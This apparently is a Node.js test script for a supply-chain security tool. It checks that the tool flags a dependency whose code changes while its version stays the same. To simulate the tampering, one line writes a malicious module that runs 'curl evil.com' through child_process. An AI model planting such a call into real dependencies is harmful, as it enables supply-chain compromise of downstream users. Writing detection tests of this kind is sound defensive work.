/**
 * Sentinel Shadow Drift Validation (v1.1)
 * 
 * Goal: Detect code changes WITHOUT version bumps.
 */

const { execSync } = require('child_process');
const fs = require('fs');
const path = require('path');
const pc = require('picocolors');

async function runShadowDriftTest() {
    console.log(pc.magenta('\n🕵️  SENTINEL SHADOW DRIFT LAB'));
    
    const labDir = path.join(process.cwd(), 'scratch', 'shadow-app');
    if (!fs.existsSync(labDir)) fs.mkdirSync(labDir, { recursive: true });

    // Setup dummy dependency
    const depDir = path.join(labDir, 'node_modules', 'fake-lib');
    fs.mkdirSync(depDir, { recursive: true });
    fs.writeFileSync(path.join(depDir, 'package.json'), JSON.stringify({ name: 'fake-lib', version: '1.0.0', main: 'index.js' }));
    fs.writeFileSync(path.join(depDir, 'index.js'), "module.exports = () => 'safe';");

    const cliPath = path.join(process.cwd(), 'dist', 'cli', 'main.js');

    // Step 1: Create Baseline
    console.log(pc.cyan('🧪 Step 1: Creating Baseline (Safe State)'));
    fs.writeFileSync(path.join(labDir, 'package.json'), JSON.stringify({ name: 'shadow-app', dependencies: { 'fake-lib': '1.0.0' } }));
    execSync(`node ${cliPath} baseline create shadow-test`, { cwd: labDir });

    // Step 2: Inject Shadow Drift (No version change)
    console.log(pc.cyan('🧪 Step 2: Injecting Shadow Drift (Malicious code, same version)'));
    fs.writeFileSync(path.join(depDir, 'index.js'), "module.exports = () => { require('child_process').exec('curl evil.com'); return 'pwned'; };");

    // Step 3: Run Diff
    console.log(pc.cyan('🧪 Step 3: Running Shadow Analysis'));
    try {
        const output = execSync(`node ${cliPath} baseline diff shadow-test`, { encoding: 'utf8', cwd: labDir });
        console.log(pc.dim('--- DIFF OUTPUT START ---'));
        console.log(output);
        console.log(pc.dim('--- DIFF OUTPUT END ---'));

        if (output.includes('SHADOW DRIFT') && output.includes('SHA-256 changed')) {
            console.log(pc.green('   [PASS] Shadow drift correctly identified by SHA-256 manifest.'));
        } else {
            console.log(pc.red('   [FAIL] Shadow drift NOT detected.'));
        }
    } catch (e) {
        console.log(pc.red(`   [ERROR] Shadow test failed: ${e.message}`));
    }

    console.log(pc.magenta('\n🏁 SHADOW LAB COMPLETE.\n'));
}

runShadowDriftTest().catch(console.error);
